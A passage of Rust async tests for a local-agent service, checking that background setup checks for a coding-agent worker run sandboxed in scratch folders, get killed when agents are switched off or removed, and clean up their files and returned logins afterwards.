        let stale = rig
            .svc
            .ask(|reply| {
                super::super::Cmd::Workers(Cmd::AskBackground { token: a.token, label: "Claude Code".into(), reply })
            })
            .await
            .unwrap()
            .err()
            .unwrap();
        assert_eq!(stale, ANOTHER_SETUP, "A's late confirm is refused as another setup, not as switched off");
        end(b.token);
        assert!(begin().await.unwrap().is_some());
    }

    /// What the actor wrote for a real check run, from the stand-in's log.
    fn check_log(rig: &Rig) -> Vec<BTreeMap<String, String>> {
        std::fs::read_to_string(rig.base.join("agent/checks.log"))
            .unwrap_or_default()
            .lines()
            .map(|l| {
                l.split('|')
                    .filter_map(|kv| kv.split_once('='))
                    .map(|(k, v)| (k.to_string(), v.to_string()))
                    .collect()
            })
            .collect()
    }

    #[tokio::test]
    async fn a_real_check_runs_the_adapter_restricted_in_an_empty_scratch_folder_then_returns_its_logins() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.real_probes.store(true, Ordering::SeqCst);
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        let log = check_log(&rig);
        assert_eq!(log.len(), 2, "{log:?}");
        assert_eq!(
            log.iter().map(|l| l["check"].as_str()).collect::<Vec<_>>(),
            ["signin", "turn"]
        );
        let root = rig.base.join("data/local-agent");
        for l in &log {
            assert_eq!((l["worker"].as_str(), l["restricted"].as_str(), l["mode"].as_str()), ("claude-code", "1", "read"));
            assert_eq!(l["empty"], "yes", "an empty folder");
            assert!(l["folder"].starts_with(root.join("background").to_str().unwrap()), "a scratch folder: {l:?}");
            assert!(!l["folder"].contains("home/project"));
            assert_eq!(l["markers"], "yes");
            assert!(l["id"].starts_with("setup-claude-code-"), "{l:?}");
            assert_eq!(l["cwd"], root.join("jobs").join(&l["id"]).display().to_string());
        }
        // Each check: swept, its logins returned, then everything made for it gone.
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while rig.logins.lock().unwrap().len() < 2 {
            assert!(tokio::time::Instant::now() < deadline, "logins not returned");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let logins = rig.logins.lock().unwrap().clone();
        for (run, l) in logins.iter().zip(&log) {
            assert_eq!(run.args.last().unwrap(), "--return-logins");
            assert!(!run.env.iter().any(|(k, _)| k == "LOCAL_AGENT_CHECK"));
            assert!(run.env.iter().any(|(k, v)| k == "LOCAL_AGENT_RESTRICTED" && v == "1"));
            let id = &l["id"];
            assert!(!root.join("jobs").join(id).exists() && !rig.scratch(id).exists());
            assert!(!root.join("fence").join(id).exists() && !root.join("fence").join(format!("{id}.open")).exists());
        }
        assert!(rig.fence_calls.lock().unwrap().iter().any(|c| c.starts_with("sweep")));
    }

    #[tokio::test]
    async fn switching_local_agents_off_kills_a_running_check_at_once_and_keeps_nothing() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.real_probes.store(true, Ordering::SeqCst);
        std::fs::write(rig.base.join("agent/hang"), "").unwrap();
        let started = std::time::Instant::now();
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while !rig.base.join("agent/hang.pid").exists() {
                assert!(tokio::time::Instant::now() < deadline, "the check never started");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            rig.svc.set_off(true).await.unwrap();
        };
        let (set, ()) = tokio::join!(rig.set_up("claude-code"), meanwhile);
        assert_eq!(set.unwrap_err(), LOCAL_AGENTS_OFF);
        assert!(started.elapsed() < Duration::from_secs(10), "not waited out (30 s)");
        #[cfg(target_os = "macos")]
        {
            let pid: i32 = std::fs::read_to_string(rig.base.join("agent/hang.pid")).unwrap().trim().parse().unwrap();
            tokio::time::sleep(Duration::from_millis(100)).await;
            // SAFETY: signal 0 only asks whether the pid exists.
            assert!(unsafe { libc::kill(pid, 0) } != 0, "the check's child was left running");
        }
        assert!(rig.on_disk().background_agents.is_empty());
        assert_eq!(check_log(&rig).len(), 1, "the test message never ran");
        // Its logins still went back, and its folders went.
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while rig.logins.lock().unwrap().is_empty() {
            assert!(tokio::time::Instant::now() < deadline, "logins not returned");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let id = check_log(&rig)[0]["id"].clone();
        assert!(!rig.base.join("data/local-agent/jobs").join(&id).exists());
    }

    #[tokio::test]
    async fn removing_the_agent_kills_its_running_check() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.real_probes.store(true, Ordering::SeqCst);
        std::fs::write(rig.base.join("agent/hang"), "").unwrap();
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while !rig.base.join("agent/hang.pid").exists() {
                assert!(tokio::time::Instant::now() < deadline, "the check never started");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            rig.remove("claude-code").await;
        };
        let (set, ()) = tokio::join!(rig.set_up("claude-code"), meanwhile);
        assert_eq!(set.unwrap_err(), "claude-code was removed on this computer");
        assert!(rig.on_disk().background_agents.is_empty());
    }

    #[tokio::test]
    async fn a_setup_check_the_last_run_left_gets_its_logins_back_and_its_folders_cleaned() {
        let id = format!("setup-claude-code-{}", uuid::Uuid::new_v4().simple());
        let unnamed = "setup-0123";
        let rig = rig_seeded(None, |_| {}, |base| {
            let root = base.join("data/local-agent");
            std::fs::create_dir_all(root.join("fence")).unwrap();
            for job in [id.as_str(), unnamed] {
                std::fs::write(root.join("fence").join(job), "").unwrap();
                std::fs::write(root.join("fence").join(format!("{job}.open")), "").unwrap();
            }
            std::fs::create_dir_all(root.join("jobs").join(&id).join("home")).unwrap();
            std::fs::create_dir_all(root.join("background").join(&id)).unwrap();
            std::fs::create_dir_all(base.join("tmp").join(&id)).unwrap();
        });
        let root = rig.base.join("data/local-agent");
        assert!(rig.svc.ask(|reply| super::super::Cmd::LeftoverLogins { reply }).await.unwrap());
        // An id that names no agent: no record, its markers go at once.
        assert!(!root.join("fence").join(unnamed).exists());
        rig.svc
            .cmds
            .send(super::super::Cmd::ReturnLeftoverLogins { launch: rig.launch.clone() })
            .unwrap();
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while rig.logins.lock().unwrap().is_empty() {
            assert!(tokio::time::Instant::now() < deadline, "logins not returned");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let run = rig.logins.lock().unwrap()[0].clone();
        assert_eq!(run.args.last().unwrap(), "--return-logins");
        assert_eq!(run.cwd, root.join("jobs").join(&id));
        assert!(run.env.iter().any(|(k, v)| k == "LOCAL_AGENT_WORKER" && v == "claude-code"));
        assert!(run.env.iter().any(|(k, v)| k == "LOCAL_AGENT_RESTRICTED" && v == "1"));
        // Then everything made for it goes.
        rig.svc.status().await.unwrap();
        for gone in [
            root.join("jobs").join(&id),
            root.join("background").join(&id),
            rig.base.join("tmp").join(&id),
            root.join("fence").join(&id),
            root.join("fence").join(format!("{id}.open")),
        ] {
            assert!(!gone.exists(), "{} left", gone.display());
        }
        assert_eq!(setup_run_worker(&id), Some("claude-code"));
        assert_eq!(setup_run_worker(unnamed), None);
        assert_eq!(setup_run_worker("setup-../x-0123456789abcdef0123456789abcdef"), None);
    }

    #[test]
    fn a_restricted_run_says_so_in_its_environment() {
        let dir = tempfile::tempdir().unwrap();
        let launch = launch_config(dir.path());
        let run = |restricted| RunSpec {
            local: None,
            model: ModelChoice::Relay,
            worker: Some(WorkerRun {
                worker: worker("claude-code"),
                adapter: "/a".into(),
                bin: "/b".into(),
                fence_dir: "/fence".into(),
                closed_ports: Vec::new(),
                tools_file: None,
                model: None,
                effort: None,
                restricted,
            }),
        };
        let has = |restricted| {
            let mut env = Vec::new();
            run(restricted).apply(&mut env, &launch);
            env.iter().any(|(k, v)| k == "LOCAL_AGENT_RESTRICTED" && v == "1")
        };
        assert!(has(true));
        assert!(!has(false), "a foreground run gets no LOCAL_AGENT_RESTRICTED");
    }
}
